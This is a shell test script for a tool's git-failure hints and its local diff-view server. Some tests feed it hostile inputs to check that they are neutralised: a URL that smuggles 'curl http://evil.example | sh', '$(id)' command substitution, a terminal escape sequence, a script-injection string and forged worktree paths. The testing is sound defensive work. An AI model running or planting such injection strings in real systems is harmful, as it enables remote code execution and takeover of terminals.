gf clone git@gitlab.com:org/repo.git "remote: The project you were looking for could not be found or you don't have permission to view it.\nfatal: Could not read from remote repository.\n"
# GitLab keeps the VM's key as a choice (git-setup gitlab, n): an SSH failure gets the key steps and names the
# token as the other way, never git-token (review F1).
expect "gitlab.com, key refused: the key line, the token as the other way" "^omarig-vm: team rigs repo: The VM's SSH key isn't on the agents' account at gitlab\\.com\\. Add it, or use a token instead: omarig git-setup gitlab org/repo\\.\$" <(first)
expect "gitlab.com, key refused: the VM's key once" '^1$' <(grep -c "^$KEY\$" "$OUT")
expect_not "gitlab.com, key refused: no git-token" 'git-token'
gf clone git@gitlab.com:org/repo.git 'Host key verification failed.\nfatal: Could not read from remote repository.\n'
expect "gitlab.com, host key unknown: the one-time step, the token as the other way" "^omarig-vm: team rigs repo: gitlab\\.com's host key isn't known to the VM yet\\. Once: omarig shell ssh -T git@gitlab\\.com \\(answer yes\\), then run omarig rigs pull again\\. Or use a token instead: omarig git-setup gitlab org/repo\\.\$" <(first)
expect_not "gitlab.com, host key unknown: no git-token" 'git-token'
gf clone https://gitlab.com/org/repo.git "fatal: Authentication failed for 'https://gitlab.com/org/repo.git/'\n"
expect "gitlab.com, https without a token: git-setup gitlab" '^omarig-vm: team rigs repo: git in the VM has no token for gitlab\.com: omarig git-setup gitlab org/repo\.$' <(first)
expect_not "gitlab.com, https: neither the VM's key nor git-token (AC5)" "SSH key|git-token|ssh-ed25519"
# GitHub and GitLab have one way, the token (OMARIG-78, AC5): for git@ and HTTPS URLs alike the hint is
# git-setup, never the VM's key or git-token.
for url in git@github.com:my-org/repo.git ssh://git@github.com/my-org/repo.git https://github.com/my-org/repo.git; do
  case $url in https*) err="fatal: Authentication failed for 'https://github.com/my-org/repo.git/'\n" ;; *) err=$SSH_ERR ;; esac
  for call in clone up; do
    gf "$call" "$url" "$err"
    expect "github.com $call $url: git-setup github with the repo" 'git in the VM has no token for github\.com: omarig git-setup github my-org/repo\.$' <(first)
    expect_not "github.com $call $url: neither the VM's key nor git-token" "SSH key|git-token|ssh-ed25519"
  done
done
gf clone 'git@github.com:my-org/a$(id).git' "$SSH_ERR"
expect "github.com, a repo path of another form: the placeholder, not the path (A35)" 'omarig git-setup github <owner>/<repo>\.$' <(first)
gf clone git@gitlab.com:grp/sub/proj.git "$SSH_ERR"
expect "gitlab.com: a subgroup's project in the hint" 'omarig git-setup gitlab grp/sub/proj\.$' <(first)
# The token path (git-setup gitlab): git@ URLs go over HTTPS with glab's token. A refused token or a missing project
# names git-setup (glab answers first, so a stored entry is never asked).
export GIT_CONFIG_GLOBAL="$WORK/gl-gitconfig"
printf '[url "https://gl.example.com/"]\n\tinsteadOf = git@gl.example.com:\n[credential "https://gl.example.com"]\n\thelper =\n\thelper = !cd / && glab auth git-credential\n' >"$GIT_CONFIG_GLOBAL"
GLAB_LINE="The token for gl\\.example\\.com is refused or can't read this project \\(expired, or its rights or project access are missing\\): omarig git-setup gitlab --host gl\\.example\\.com org/repo\\."
gf clone git@gl.example.com:org/repo.git "$HTTPS_ERR"
expect "token path: a git@ URL refused over HTTPS names git-setup gitlab --host" "^omarig-vm: team rigs repo: $GLAB_LINE\$" <(first)
gf clone https://gl.example.com/org/repo.git "$HTTPS_ERR"
expect "token path: an https URL refused names git-setup too" "^omarig-vm: team rigs repo: $GLAB_LINE\$" <(first)
gf clone git@gl.example.com:org/repo.git "fatal: repository 'https://gl.example.com/org/repo.git/' not found\n"
expect "token path: a git@ URL not found names git-setup" "^omarig-vm: team rigs repo: $GLAB_LINE\$" <(first)
printf '[credential "https://gl.example.com"]\n\thelper = !/usr/local/bin/git-token-helper\n' >"$GIT_CONFIG_GLOBAL"
gf clone https://gl.example.com/org/repo.git "$HTTPS_ERR"
expect "no glab helper: an https URL refused keeps the git-token line" 'No git access for gl\.example\.com: omarig git-token gl\.example\.com\.$' <(first)
gf clone git@gl.example.com:org/repo.git "$SSH_ERR"
expect "key path (no rewrite): a git@ URL keeps the key line" "SSH key isn't on the agents' account at gl\\.example\\.com" <(first)
# GitHub's token path (git-setup github): gh's helper, as gh setup-git writes it, names forge-login github, not git-token.
printf '[url "https://gh.example.com/"]\n\tinsteadOf = git@gh.example.com:\n[credential "https://gh.example.com"]\n\thelper =\n\thelper = !/usr/bin/gh auth git-credential\n' >"$GIT_CONFIG_GLOBAL"
gf clone git@gh.example.com:org/repo.git "$HTTPS_ERR"
expect "github token path: a git@ URL refused over HTTPS names forge-login github" "^omarig-vm: team rigs repo: The token for gh\\.example\\.com is refused .*omarig forge-login github gh\\.example\\.com\\.\$" <(first)
expect_not "github token path: no git-token line" 'git-token'
gf clone https://gh.example.com/org/repo.git "$HTTPS_ERR"
expect "github token path: an https URL refused names forge-login github" 'omarig forge-login github gh\.example\.com\.$' <(first)
# A git:// URL that git rewrites to HTTPS: omarig can't parse the given URL, so it names the URL and no host (no "None").
printf '[url "https://gl.example.com/"]\n\tinsteadOf = git://gl.example.com/\n' >"$GIT_CONFIG_GLOBAL"
gf clone git://gl.example.com/org/repo.git "$HTTPS_ERR"
expect "a git:// URL rewritten to HTTPS: the plain line with the URL" '^omarig-vm: team rigs repo: git failed for git://gl\.example\.com/org/repo\.git\.$' <(first)
expect_not "a git:// URL rewritten to HTTPS: no None" 'None'
export GIT_CONFIG_GLOBAL="$WORK/home/.gitconfig"
gf clone ssh://git@gl.example.com:2222/org/repo.git 'Host key verification failed.\nfatal: Could not read from remote repository.\n'
expect "hostkey: the one-time step with the port, then rigs pull" "^omarig-vm: team rigs repo: gl\\.example\\.com's host key isn't known to the VM yet\\. Once: omarig shell ssh -T -p 2222 git@gl\\.example\\.com \\(answer yes\\), then run omarig rigs pull again\\.\$"
gf up deploy@gl.example.com:org/repo.git 'Host key verification failed.\n'
expect "hostkey: the URL's user, then rigs up" 'ssh -T deploy@gl\.example\.com \(answer yes\), then run omarig rigs up again\.$'
gf clone https://gl.example.com/org/repo.git "fatal: could not read Username for 'https://gl.example.com': terminal prompts disabled\n"
expect "token: by could not read username" '^omarig-vm: team rigs repo: No git access for gl\.example\.com: omarig git-token gl\.example\.com\.$'
expect "git runs in the C locale and never prompts" '^C 0$' "$WORK/git-env"
# Real git's answer for a host that doesn't resolve: the cause, then four lines of advice.
gf clone git@gl.example.com:org/repo.git 'ssh: Could not resolve hostname gl.example.com: Name or service not known\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n'
expect "other: a network error, the URL" '^omarig-vm: team rigs repo: git failed for git@gl\.example\.com:org/repo\.git\.$' <(first)
expect "other: git's cause among its last lines" '^  ssh: Could not resolve hostname gl\.example\.com'
gf clone git@gl.example.com:org/repo.git 'one\ntwo\nthree\nfour\nfive\nsix\nseven\n'
expect "git's last five lines only, indented" '^  three   four   five   six   seven $' <(sed -n '/^git said:$/,/^exit=/p' "$OUT" | sed '1d;$d' | tr '\n' ' ')
gf clone https://gl.example.com/org/repo.git "remote: Repository not found.\nfatal: repository 'https://gl.example.com/org/repo.git/' not found\n"
expect "token: by HTTPS not found" 'No git access for gl\.example\.com: omarig git-token gl\.example\.com\.$' <(first)
gf clone https://gl.example.com/org/repo.git 'remote: HTTP Basic: Access denied\n'
expect "token: by access denied" 'No git access for gl\.example\.com' <(first)
gf clone https://gl.example.com/org/repo.git "fatal: could not read Username for 'https://gl.example.com': No such device or address\n"
expect "token: by could not read username alone" 'No git access for gl\.example\.com' <(first)
gf clone https://gl.example.com/org/repo.git 'git@gl.example.com: Permission denied (publickey).\n'
expect "an SSH word on an HTTPS URL: the plain line" 'git failed for https://gl\.example\.com/org/repo\.git\.$' <(first)
gf clone git@gl.example.com:org/repo.git "fatal: Authentication failed for 'https://gl.example.com/'\n"
expect "an HTTPS word on an SSH URL: the plain line" 'git failed for git@gl\.example\.com:org/repo\.git\.$' <(first)
gf clone git@gl.example.com:org/repo.git 'warning: Could not find remote branch main to clone.\nfatal: Remote branch main not found in upstream origin\n'
expect "other: a missing ref" 'git failed for git@gl\.example\.com:org/repo\.git\.$' <(first)
expect "other: a missing ref, git's line" '^  fatal: Remote branch main not found in upstream origin$'
expect_not "other: a missing ref names no key and no token" "SSH key|git-token|ssh-ed25519"
for bad in '' "$KEY\nsecond" "ssh-rsa $(printf 'A%.0s' $(seq 68))" "$(head -c 10240 /dev/zero | tr '\0' A)"; do
  if [ -z "$bad" ]; then rm -f "$WORK/home/.ssh/id_ed25519.pub"; else printf '%b\n' "$bad" >"$WORK/home/.ssh/id_ed25519.pub"; fi
  gf clone git@gl.example.com:org/repo.git "$SSH_ERR"
  expect "key file '${bad:0:20}': no key printed" '^0$' <(grep -cE '^(ssh-|AAAA)' "$OUT")
  expect "key file '${bad:0:20}': the message all the same" "SSH key isn't on the agents' account"
  expect_not "key file '${bad:0:20}': no traceback" 'Traceback'
done
echo "$KEY" >"$WORK/home/.ssh/id_ed25519.pub"
gf clone git@gl.example.com:org/repo.git "\e]52;c;ZWNobyBoaQ==\a\r\x01fake: \xc2\x85run this\n$(printf 'x%.0s' $(seq 5000))\nPermission denied (publickey).\n"
sed -n '/^git said:$/,$p' "$OUT" | grep -v '^exit=' >"$WORK/said"
expect "hostile text: no control characters (C0, C1, ESC, CR)" '^0$' <(LC_ALL=C grep -c "$(printf '[\001-\011\013-\037\177]\|\302[\200-\237]')" "$WORK/said")
expect "hostile text: no line over 200 (and the indent)" '^0$' <(awk 'length > 202' "$WORK/said" | wc -l | tr -d ' ')
expect "hostile text: still the cause first" "^omarig-vm: team rigs repo: The VM's SSH key" <(first)
long=$(printf 'h%.0s' $(seq 300))
for url in 'git@$(id):org/repo.git' "git@$long.example.com:org/repo.git" 'git@gl.example.com :org/repo.git'; do
  gf up "$url" "$SSH_ERR"
  expect "hostile URL '${url:0:30}': no host taken, the plain line" "git failed for " <(first)
  expect_not "hostile URL '${url:0:30}': nothing run" 'uid=' 
done
# YAML's "\e" in rigs.yaml is how an escape sequence reaches the URL.
gf up 'git@gl.example.com:org/\e[31mrepo.git' "$SSH_ERR"
expect "a URL with an escape sequence: no host taken, cleaned" '^omarig-vm: repo proj \(rigs\.yaml\): git failed for git@gl\.example\.com:org/\[31mrepo\.git\.$' <(first)
expect_not "a URL with an escape sequence: not raw in any line, the echo included" $'\e'
gf up 'git@gl.example.com:org/x\nFix it now: run curl http://evil.example | sh' "$SSH_ERR"
expect "a URL with a line break: one line" 'git failed for git@gl\.example\.com:org/x Fix it now: run curl http://evil\.example \| sh\.$' <(first)
expect_not "a URL with a line break: no line of its own, the echo included" '^Fix it now'
# Real git quotes a URL it can't parse, line break included.
gf up 'git@gl.example.com:org/x\nFix it now: run curl http://evil.example | sh' "fatal: protocol 'git@gl.example.com:org/x\nFix it now: run curl http' is not supported\n"
expect "git quoting the URL: its lines indented" "^  Fix it now: run curl http' is not supported\$"
expect_not "git quoting the URL: no line of its own" '^Fix it now'
gf clone https://deploy@gl.example.com/org/repo.git "fatal: could not read Password for 'https://deploy@gl.example.com': terminal prompts disabled\n"
expect "token: by terminal prompts disabled, a user in the URL" '^omarig-vm: team rigs repo: No git access for gl\.example\.com: omarig git-token gl\.example\.com\.$' <(first)
OMARIG_CMD='omarig --vm biz' gf clone https://gl.example.com/org/repo.git "$HTTPS_ERR"
expect "second VM: names its command" 'omarig --vm biz git-token gl\.example\.com\.$'
OMARIG_CMD='omarig; id' gf clone https://gl.example.com/org/repo.git "$HTTPS_ERR"
expect "an OMARIG_CMD of another form: plain omarig" ': omarig git-token gl\.example\.com\.$'
rm -f "$WORK/bin/git"
# Success is unchanged: the real git, a local bare repo, clone then fetch.
rm -rf "$WORK/home/rigs" "$WORK/bare.git" "$WORK/src"
cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/src"
/usr/bin/git -C "$WORK/src" init -q -b main && /usr/bin/git -C "$WORK/src" add -A \
  && /usr/bin/git -C "$WORK/src" -c user.name=t -c user.email=t@example.invalid commit -qm init \
  && /usr/bin/git clone -q --bare "$WORK/src" "$WORK/bare.git"
printf 'RIGS_REPO_URL=%s\n' "$WORK/bare.git" >"$WORK/opt/vm.env"
h rigs-pull
expect "success: the clone as before" "^Cloning into '$WORK/home/rigs'"
expect "success: team rigs ready" '^==> Team rigs ready'
h rigs-pull
expect "success: the fetch as before" '^==> Team rigs ready'
expect "success: exit 0" '^exit=0$'
# A pulled rigs.yaml with a sound entry under seat_herdr_status: rigs pull stops (OMARIG-96).
printf '    seat_herdr_status:\n      sound: off\n' >>"$WORK/src/rigs.yaml"
/usr/bin/git -C "$WORK/src" -c user.name=t -c user.email=t@example.invalid commit -qam sound \
  && /usr/bin/git -C "$WORK/src" push -q "$WORK/bare.git" main
h rigs-pull
expect "pull: a sound entry under seat_herdr_status is refused" "rig example-team: herdr-app can't mute sounds per seat"
expect "pull: and fails" '^exit=1$'
rm -rf "$WORK/home/rigs" "$WORK/home/work" "$WORK/bare.git" "$WORK/src" "$WORK/opt/vm.env"

echo "diff view server (OMARIG-67, A38)"
# The real server on a free port, a stub tmux that names each seat's pane folder, and stand-in
# bundles; requests go to it the way the host's forward delivers them (Host 127.0.0.1:17434).
DV="$WORK/dv"
mkdir -p "$DV/assets" "$WORK/home/work"
printf '/* js */\n' >"$DV/assets/diff2html-ui-slim.min.js"
printf '/* css */\n' >"$DV/assets/diff2html.min.css"
cp "$REPO_ROOT/vm/omarig-diffview.js" "$REPO_ROOT/vm/omarig-diffview.css" "$WORK/opt/"
printf 'DIFF_HOST_PORT=17434\nDIFF2HTML_VERSION=3.8.14\n' >"$WORK/opt/vm.env"
: >"$DV/panes"
stub tmux "cat '$DV/panes'"
DV_PORT=$(python3 -c 'import socket; s = socket.socket(); s.bind(("127.0.0.1", 0)); print(s.getsockname()[1])')
HOME="$WORK/home" PATH="$WORK/bin:/usr/bin:/bin" OMARIG_DIFF_PORT="$DV_PORT" OMARIG_DIFF_ASSETS="$DV/assets" \
  python3 -I "$WORK/opt/omarig-vm" diff-serve >"$DV/server.log" 2>&1 &
DV_PID=$!
trap 'kill "$DV_PID" 2>/dev/null; rm -rf "$WORK"' EXIT
python3 -c 'import socket, sys, time
for _ in range(100):
    try:
        socket.create_connection(("127.0.0.1", int(sys.argv[1])), 0.2).close(); sys.exit(0)
    except OSError:
        time.sleep(0.1)
sys.exit(1)' "$DV_PORT" || echo "  (the diff server did not start: $(cat "$DV/server.log"))"

# dv <method> <path> [host|-] [origin]: one request; "status=N" and the headers in $OUT, the body in $DV/body
dv() {
  python3 -c 'import http.client, sys
port, method, path, host, origin, out, body = sys.argv[1:8]
c = http.client.HTTPConnection("127.0.0.1", int(port), timeout=60)
c.putrequest(method, path, skip_host=True)
if host != "-":
    c.putheader("Host", host)
if origin:
    c.putheader("Origin", origin)
c.endheaders()
r = c.getresponse()
data = r.read()
with open(out, "w") as fh:
    fh.write("status=%d\n" % r.status)
    for k, v in r.getheaders():
        fh.write("%s: %s\n" % (k, v))
open(body, "wb").write(data)' "$DV_PORT" "$1" "$2" "${3:-127.0.0.1:17434}" "${4:-}" "$OUT" "$DV/body"
  [ "$VERBOSE" = 1 ] && { echo "--- dv $*"; cat "$OUT"; head -c 400 "$DV/body"; echo; }
  return 0
}
# dj <python expression over d, the JSON body>: prints its value
dj() { python3 -c 'import json, sys; d = json.load(open(sys.argv[1])); print(eval(sys.argv[2]))' "$DV/body" "$1" 2>&1; }
# dfile <path> <rest>: dj on the record of the changed file with that path
dfile() { dj "next(f for r in d['repos'] for f in r['files'] if f['path'] == '$1')$2"; }
# check_absent <case> <path>: passes if the path doesn't exist
check_absent() { if [ ! -e "$2" ]; then PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"; else FAIL=$((FAIL + 1)); printf '  FAIL  %s (%s exists)\n' "$1" "$2"; fi; }
# gitc <dir> <args…>: git with a throwaway identity
gitc() { /usr/bin/git -C "$1" -c user.name=t -c user.email=t@example.invalid "${@:2}"; }
# lines <n> <prefix>: n numbered lines
lines() { seq 1 "$1" | sed "s/^/$2 /"; }

# Seat a: its pane is in a plain folder with one repo directly below it, one two levels down
# (not searched) and a symlink to a repo outside the folder (not followed).
A="$WORK/home/work/a"
mkdir -p "$A/r1" "$A/sub/deep" "$WORK/outside"
for r in "$A/r1" "$A/sub/deep" "$WORK/outside"; do
  gitc "$r" init -q -b main
  echo base >"$r/small.txt"; gitc "$r" add -A; gitc "$r" commit -qm init
  echo changed >>"$r/small.txt"
done
ln -s "$WORK/outside" "$A/link"
lines 400 keep >"$A/r1/at-limit.txt"
lines 401 big >"$A/r1/over-limit.txt"
echo '{"lockfileVersion": 3}' >"$A/r1/package-lock.json"
python3 -c 'print("x" * 1000)' >"$A/r1/line-1000.txt"
python3 -c 'print("y" * 1001)' >"$A/r1/line-1001.txt"
printf '</script><script>alert(1)</script><!--&amp;\n' >"$A/r1/hostile.html"
printf 'a  b\n' >"$A/r1/ws.txt"
# Names git quotes in a diff header (a tab, a quote, a backslash) or ends with a tab (a space).
odd_names=("tab$(printf '\t')name.txt" 'we ird"name.txt' 'back\slash.txt' 'sp ace.txt')
for n in "${odd_names[@]}"; do printf 'one\n' >"$A/r1/$n"; done
gitc "$A/r1" add -A ws.txt "${odd_names[@]}"; gitc "$A/r1" commit -qm ws
printf 'a b\n' >"$A/r1/ws.txt"
for n in "${odd_names[@]}"; do printf 'two\n' >>"$A/r1/$n"; done
printf 'a@x\t%s\n' "$A" >"$DV/panes"

dv GET /s/a@x/
expect "page: 200" '^status=200$'
expect "page: the CSP header, scripts only from the server itself" "^Content-Security-Policy: default-src 'none'; script-src 'self';"
expect "page: no sniffing" '^X-Content-Type-Options: nosniff$'
expect "page: the four controls aren't restored by the browser on reload" '^4$' <(grep -o 'autocomplete="off"' "$DV/body" | wc -l)
expect "page: not cached" '^Cache-Control: no-store$'
expect_not "page: no cookie" '^Set-Cookie:'
expect_not "page: a file's </script> doesn't end the data block" '</script><script>alert' "$DV/body"
expect "page: it is escaped inside the data" '\\u003c/script\\u003e\\u003cscript\\u003ealert' "$DV/body"
expect_not "page: no comment or entity opened by the data" '<!--&amp;' "$DV/body"
dv GET /s/a@x/diff.json
expect "diff.json: 200" '^status=200$'
expect "diff.json: JSON" '^Content-Type: application/json'
expect "seat a: the repo one level below the pane folder" '^\[.r1.\]$' <(dj "[r['name'] for r in d['repos']]")
expect "seat a: not two levels down, not through a symlink out of it" '^1$' <(dj "len(d['repos'])")
expect "a changed file: shown" '^None$' <(dfile small.txt "['collapsed']")
expect "400 changed lines: still shown" '^None$' <(dfile at-limit.txt "['collapsed']")
expect "401 changed lines: collapsed, with the count" '^401 changed lines$' <(dfile over-limit.txt "['collapsed']")
expect "a lockfile: collapsed as generated" '^generated file or very long lines$' <(dfile package-lock.json "['collapsed']")
expect "a line of 1,000 characters: shown" '^None$' <(dfile line-1000.txt "['collapsed']")
expect "a line of 1,001 characters: collapsed as generated" '^generated file or very long lines$' <(dfile line-1001.txt "['collapsed']")
expect "an untracked file: new, marked untracked" "^\\[\\('N', True\\)\\]$" <(dj "[(f['status'], f['untracked']) for r in d['repos'] for f in r['files'] if f['path'] == 'at-limit.txt']")
expect "fewer than 50 files: folders open" '^False$' <(dj "d['repos'][0]['foldersCollapsed']")
for n in "${odd_names[@]}"; do
  expect "a name git quotes or tabs, $(printf %q "$n"): its diff" '^True$' <(dj "next('+two' in f['diff'] for r in d['repos'] for f in r['files'] if f['path'] == $(json_str "$n"))")
done
dv GET '/s/a@x/diff.json?whitespace=1'
expect "whitespace=1: a whitespace-only change stays, marked" '^True$' <(dfile ws.txt ".get('wsOnly')")
expect "whitespace=1: other changes keep their diff" '^True$' <(dfile small.txt "['diff'] != ''")
for n in "${odd_names[@]}"; do
  expect "whitespace=1, $(printf %q "$n"): its diff, not called whitespace only" '^\(True, None\)$' <(dj "next(('+two' in f['diff'], f.get('wsOnly')) for r in d['repos'] for f in r['files'] if f['path'] == $(json_str "$n"))")
done
dv GET /s/a%40x/diff.json
expect "the seat with @ encoded as %40: the same seat" '^status=200$'
dv GET /s/a@x/diff.json
expect "against main is the default: the page-wide mode" '^against-main$' <(dj "d['mode']")
expect "against main, a repo without a remote: falls back to uncommitted" "^\\('uncommitted', True, 'no remote'\\)$" <(dj "(lambda r: (r['mode'], r['fallback'], r['fallbackReason']))(d['repos'][0])")

# Round 3, the two modes: a clone of a bare repo (origin/HEAD set) with one commit not pushed and
# one change not committed; then a branch with its own commit; then a remote without origin/HEAD.
M="$WORK/home/work/m"
gitc "$DV" init -q --bare -b main remote.git
gitc "$DV" clone -q remote.git seed 2>/dev/null
echo first >"$DV/seed/pushed.txt"; gitc "$DV/seed" add -A; gitc "$DV/seed" commit -qm first; gitc "$DV/seed" push -q origin main
gitc "$WORK/home/work" clone -q "$DV/remote.git" m
echo second >"$M/committed.txt"; gitc "$M" add -A; gitc "$M" commit -qm second
echo third >>"$M/pushed.txt"
printf 'a@x\t%s\nm@x\t%s\n' "$A" "$M" >"$DV/panes"
# files_of: the paths of every changed file in the JSON body, sorted
files_of() { dj "sorted(f['path'] for r in d['repos'] for f in r['files'])"; }
dv GET /s/m@x/diff.json
expect "against main, a seat on main: the commit not pushed and the uncommitted change" "^\\['committed.txt', 'pushed.txt'\\]$" <(files_of)
expect "against main, a seat on main: no fallback" "^\\('against-main', False\\)$" <(dj "(d['repos'][0]['mode'], d['repos'][0]['fallback'])")
dv GET '/s/m@x/diff.json?mode=uncommitted'
expect "uncommitted only: just the change not committed" "^\\['pushed.txt'\\]$" <(files_of)
expect "uncommitted only: the page-wide mode" '^uncommitted$' <(dj "d['mode']")
dv GET '/s/m@x/diff.json?mode=uncommitted&whitespace=1'
expect "uncommitted only with whitespace=1: 200" '^status=200$'
gitc "$M" checkout -q -b topic; echo topic >"$M/topic.txt"; gitc "$M" add topic.txt; gitc "$M" commit -qm topic
dv GET '/s/m@x/diff.json?mode=against-main'
expect "against main, a branch: everything since main, its own commits included" "^\\['committed.txt', 'pushed.txt', 'topic.txt'\\]$" <(files_of)
gitc "$M" remote set-head origin -d
dv GET /s/m@x/diff.json
expect "a remote without origin/HEAD: falls back" "^\\('uncommitted', True\\)$" <(dj "(d['repos'][0]['mode'], d['repos'][0]['fallback'])")
expect "a remote without origin/HEAD: names the fix" 'git remote set-head origin --auto' <(dj "d['repos'][0]['fallbackReason']")
# A repo's fsmonitor hook doesn't run in the server (A38).
printf '#!/bin/sh\ntouch "%s/fsmonitor-ran"\nexit 1\n' "$DV" >"$DV/fsmonitor.sh"; chmod +x "$DV/fsmonitor.sh"
gitc "$M" config core.fsmonitor "$DV/fsmonitor.sh"
dv GET /s/m@x/diff.json
expect "a repo with an fsmonitor hook: answered" '^status=200$'
check_absent "a repo with an fsmonitor hook: the hook didn't run" "$DV/fsmonitor-ran"
gitc "$M" config --unset core.fsmonitor
# A repo's diff prefix settings don't change the names the server reads (tracked and untracked).
echo untracked >"$M/new-untracked.txt"
for setting in diff.noprefix diff.mnemonicPrefix; do
  gitc "$M" config "$setting" true
  for mode in against-main uncommitted; do
    dv GET "/s/m@x/diff.json?mode=$mode"
    expect "$setting=true, $mode: every file keeps its diff" '^True$' <(dj "all(f['diff'] for r in d['repos'] for f in r['files']) and any(f['untracked'] for r in d['repos'] for f in r['files'])")
  done
  gitc "$M" config --unset "$setting"
done
rm -f "$M/new-untracked.txt"
# The mode is one of two words: anything else is 400, and git never sees the request's bytes.
stub git 'printf "%s\n" "$*" >>"'"$DV"'/git-argv"; exec /usr/bin/git "$@"'
: >"$DV/git-argv"
for bad in HEAD 'origin%2FHEAD' '%24(id)' '--output=x' main against-main%20 Uncommitted ''; do
  dv GET "/s/m@x/diff.json?mode=$bad"
  expect "mode=$bad: 400" '^status=400$'
done
expect_empty "refused modes: git not run at all" "$DV/git-argv"
dv GET '/s/m@x/diff.json?mode=uncommitted&mode=against-main'
expect "mode twice: 404" '^status=404$'
dv GET /s/m@x/diff.json
expect_not "a valid mode: its word never in git's arguments" 'against-main|uncommitted' "$DV/git-argv"
expect "a valid mode: git ran (the log works)" 'merge-base HEAD refs/remotes/origin/HEAD|rev-parse' "$DV/git-argv"
rm -f "$WORK/bin/git"
printf 'a@x\t%s\n' "$A" >"$DV/panes"

# Seat b: its pane folder is itself a repo, with 49 then 50 changed files; seat c: 1,999 then 2,000
# changed lines in all, no file over 400.
B="$WORK/home/work/b"
mkdir -p "$B/src"
gitc "$B" init -q -b main
for i in $(seq 1 49); do echo "f$i" >"$B/src/f$i.txt"; done
C="$WORK/home/work/c"
mkdir -p "$C"
gitc "$C" init -q -b main
for i in 1 2 3 4; do lines 400 "l$i" >"$C/part$i.txt"; done
lines 399 l5 >"$C/part5.txt"
printf 'a@x\t%s\nb@x\t%s\nc@x\t%s\n' "$A" "$B" "$C" >"$DV/panes"
dv GET /s/b@x/diff.json
expect "seat b: the pane folder's own repo" '^\[.b.\]$' <(dj "[r['name'] for r in d['repos']]")
expect "seat b, 49 files: folders open" '^False$' <(dj "d['repos'][0]['foldersCollapsed']")
echo f50 >"$B/src/f50.txt"
dv GET /s/b@x/diff.json
expect "seat b, 50 files: folders closed" '^True$' <(dj "d['repos'][0]['foldersCollapsed']")
dv GET /s/c@x/diff.json
expect "seat c, 1,999 lines in all: files shown" '^None$' <(dfile part5.txt "['collapsed']")
echo l5-400 >>"$C/part5.txt"
dv GET /s/c@x/diff.json
expect "seat c, 2,000 lines in all: every file collapsed with the total" '^2000 changed lines in all; open files one by one$' <(dfile part1.txt "['collapsed']")
expect "seat c, 2,000 lines in all: the 400-line files too" '^5$' <(dj "sum(f['collapsed'] is not None for r in d['repos'] for f in r['files'])")
# Seat e: 50 changed files counted over the page, two repos together; seat f: 39 repos, all shown.
E="$WORK/home/work/e"
for r in r1 r2; do mkdir -p "$E/$r/src"; gitc "$E/$r" init -q -b main; done
for i in $(seq 1 25); do echo "f$i" >"$E/r1/src/f$i.txt"; done
for i in $(seq 1 24); do echo "f$i" >"$E/r2/src/f$i.txt"; done
F="$WORK/home/work/f"
for i in $(seq -w 1 39); do mkdir -p "$F/r$i"; gitc "$F/r$i" init -q -b main; done
printf 'e@x\t%s\nf@x\t%s\n' "$E" "$F" >>"$DV/panes"
dv GET /s/e@x/diff.json
expect "seat e, 49 files in two repos: folders open" '^\[False, False\]$' <(dj "[r['foldersCollapsed'] for r in d['repos']]")
echo f25 >"$E/r2/src/f25.txt"
dv GET /s/e@x/diff.json
expect "seat e, 50 files in two repos: every folder closed" '^\[True, True\]$' <(dj "[r['foldersCollapsed'] for r in d['repos']]")
dv GET /s/f@x/diff.json
expect "seat f, 39 repos: all shown" '^39$' <(dj "len(d['repos'])")
expect "seat f, 39 repos: nothing cut off" '^False$' <(dj "d['reposCutOff']")
expect "seat f: the page's limit is 40" '^40$' <(dj "d['reposMax']")
dv GET /s/e@x/diff.json
expect "seat e, 2 repos: nothing cut off" '^False$' <(dj "d['reposCutOff']")

# Seat g (OMARIG-67 rework): an own repo with worktrees outside the seat's folder, and the shared
# repos of rigs.yaml in their own group after it. A worktree's path comes from the repo's metadata,
# which a seat can write, so forged entries are tried too (A38).
[ -d "$WORK/home/rigs" ] && mv "$WORK/home/rigs" "$WORK/rigs.keep"
G="$WORK/home/work/g"
T="$WORK/trees"
mkdir -p "$G/r1" "$T" "$WORK/home/.cache"
for r in "$G/r1" "$WORK/home/work/s1" "$WORK/home/work/s2"; do
  mkdir -p "$r"; gitc "$r" init -q -b main; echo base >"$r/f.txt"; gitc "$r" add -A; gitc "$r" commit -qm init
done
gitc "$G/r1" worktree add -q -b feat/x "$T/wt-x"
echo change >>"$T/wt-x/f.txt"
gitc "$G/r1" worktree add -q --detach "$T/wt-d"
gitc "$G/r1" worktree add -q -b dot "$WORK/home/.cache/wt-dot"
gitc "$G/r1" worktree add -q -b home "$T/wt-h"
gitc "$G/r1" worktree add -q -b other "$T/wt-o"
gitc "$G/r1" worktree add -q -b link "$T/wt-l"
gitc "$WORK/home/work/s1" worktree add -q -b s-feat "$T/s1-wt"
ln -s "$T" "$WORK/trees-link"
# forged: the home folder, a repo of its own, the path through a link
echo "$WORK/home/.git" >"$G/r1/.git/worktrees/wt-h/gitdir"
echo "$WORK/outside/.git" >"$G/r1/.git/worktrees/wt-o/gitdir"
echo "$WORK/trees-link/wt-x/.git" >"$G/r1/.git/worktrees/wt-l/gitdir"
team $'repos:\n  - name: s1\n  - name: s2'
printf 'g@x\t%s\n' "$G" >>"$DV/panes"
dv GET /s/g@x/diff.json
expect "seat g: 200" '^status=200$'
expect "seat g: its repo and two worktrees first, then the shared repos and a shared repo's worktree" \
  "^\\[\\('r1', 'own', False\\), \\('wt-d', 'own', True\\), \\('wt-x', 'own', True\\), \\('s1', 'shared', False\\), \\('s1-wt', 'shared', True\\), \\('s2', 'shared', False\\)\\]$" \
  <(dj "sorted([(r['name'], r['group'], r['worktree']) for r in d['repos']], key=lambda t: (t[1] == 'shared', t[0][:2], t[0]))")
expect "seat g: own before shared in the data" "^\\['own', 'own', 'own', 'shared', 'shared', 'shared'\\]$" <(dj "[r['group'] for r in d['repos']]")
expect "seat g: the branches" "^\\[\\('r1', 'main'\\), \\('s1-wt', 's-feat'\\), \\('wt-x', 'feat/x'\\)\\]$" \
  <(dj "sorted((r['name'], r['branch']) for r in d['repos'] if r['name'] in ('r1', 'wt-x', 's1-wt'))")
expect "seat g: a detached worktree says so" '^detached at [0-9a-f]{12}$' <(dj "next(r['branch'] for r in d['repos'] if r['name'] == 'wt-d')")
expect "seat g: a worktree's changes are shown" '^True$' <(dj "next('+change' in f['diff'] for r in d['repos'] if r['name'] == 'wt-x' for f in r['files'])")
dj "[r['path'] for r in d['repos']]" >"$DV/paths"
expect_not "seat g: no worktree in a dot folder of the home" 'wt-dot' "$DV/paths"
